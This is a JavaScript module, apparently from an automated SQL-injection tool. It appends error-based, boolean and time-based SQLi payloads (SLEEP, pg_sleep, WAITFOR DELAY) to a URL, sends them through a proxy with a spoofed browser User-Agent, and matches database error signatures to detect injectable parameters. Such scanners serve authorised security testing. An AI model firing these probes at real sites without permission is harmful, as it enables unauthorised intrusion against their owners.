const axios = require('axios');

/**
 * FastPath — Instant detection for obvious SQLi without waiting for AI brain.
 * Uses quick error-based and time-based probes.
 */
class FastPath {
  constructor(logger, proxy) {
    this.logger = logger;
    this.proxy = proxy;
    this.timeout = 15000;
  }

  async quickProbe(url) {
    const results = [];
    const probes = [
      { payload: "'", name: 'single_quote', type: 'error' },
      { payload: "' AND 1=1--", name: 'bool_true', type: 'boolean' },
      { payload: "' AND 1=2--", name: 'bool_false', type: 'boolean' },
      { payload: "' AND SLEEP(5)--", name: 'mysql_sleep', type: 'time' },
      { payload: "' AND pg_sleep(5)--", name: 'pg_sleep', type: 'time' },
      { payload: "'; WAITFOR DELAY '0:0:5'--", name: 'mssql_waitfor', type: 'time' }
    ];

    for (const probe of probes) {
      try {
        const testUrl = this.inject(url, probe.payload);
        const start = Date.now();
        const resp = await axios.get(testUrl, {
          proxy: this.proxy,
          timeout: this.timeout,
          validateStatus: () => true,
          headers: { 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' }
        });
        const elapsed = Date.now() - start;

        if (probe.type === 'error') {
          const errors = this.detectErrors(resp.data);
          if (errors.length > 0) {
            results.push({ found: true, type: 'error_based', db: errors[0], payload: probe.payload, url: url });
            break;
          }
        } else if (probe.type === 'time' && elapsed > 4000) {
          results.push({ found: true, type: 'time_based', payload: probe.payload, delay: elapsed, url: url });
          break;
        }
      } catch (e) {
        // Network error, skip
      }
    }

    return results;
  }

  inject(url, payload) {
    if (url.includes('?')) {
      return url + payload;
    }
    return url + '?id=1' + payload;
  }

  detectErrors(text) {
    const signatures = [
      { db: 'mysql', pattern: /SQL syntax.*MySQL|Warning.*mysql_|MySQL server version/i },
      { db: 'postgresql', pattern: /PostgreSQL.*ERROR|Warning.*pg_/i },
      { db: 'mssql', pattern: /Driver.*SQL[\-\_\ ]*Server|OLE DB.*SQL Server/i },
      { db: 'oracle', pattern: /\bORA-[0-9]{4,5}|Oracle error/i },
      { db: 'sqlite', pattern: /SQLiteException|SQLite.*error/i }
    ];
    const found = [];
    for (const sig of signatures) {
      if (sig.pattern.test(text)) found.push(sig.db);
    }
    return found;
  }
}

module.exports = FastPath;

